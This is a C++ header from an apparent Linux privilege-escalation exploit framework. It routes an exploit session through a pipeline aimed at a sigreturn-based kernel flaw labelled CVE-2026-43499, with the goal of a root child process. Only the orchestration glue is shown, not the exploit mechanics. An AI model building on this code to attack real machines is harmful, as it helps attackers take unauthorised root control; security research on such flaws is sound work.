#ifndef LSPRIVILEGE_ORCHESTRATOR_HPP
#define LSPRIVILEGE_ORCHESTRATOR_HPP

#include "route/component_catalog.hpp"
#include "route/pipeline.hpp"
#include "route/route_policy.hpp"
#include "session/backend/cve_2026_43499_sigreturn_backend.hpp"
#include "session/exploit_session.hpp"
#include "session/root_child_frontend.hpp"

namespace lsprivilege::runtime {
    [[nodiscard]] inline RunResult run_orchestrated_pipeline(
        session::ExploitSession &exploit_session, const ComponentSelection &selection,
        const profile::kernel_offsets &decoded, const char *debug_dir, bool force_attack) {
        if (dispatch_target(selection) !=
            DispatchTarget::RootChild_Cve43499Sigreturn_SigreturnStack) {
            return RunResult{.code = RunCode::Rejected};
        }
        using P = Pipeline<session::frontend::RootChildPolicy,
                           session::backend::Cve2026_43499SigreturnPolicy,
                           route::SigreturnPolicy>;
        static_assert(
            P::target == DispatchTarget::RootChild_Cve43499Sigreturn_SigreturnStack,
            "dispatch target must match the pipeline");
        return P::run(exploit_session, decoded, debug_dir, force_attack);
    }
} // namespace lsprivilege::runtime

#endif
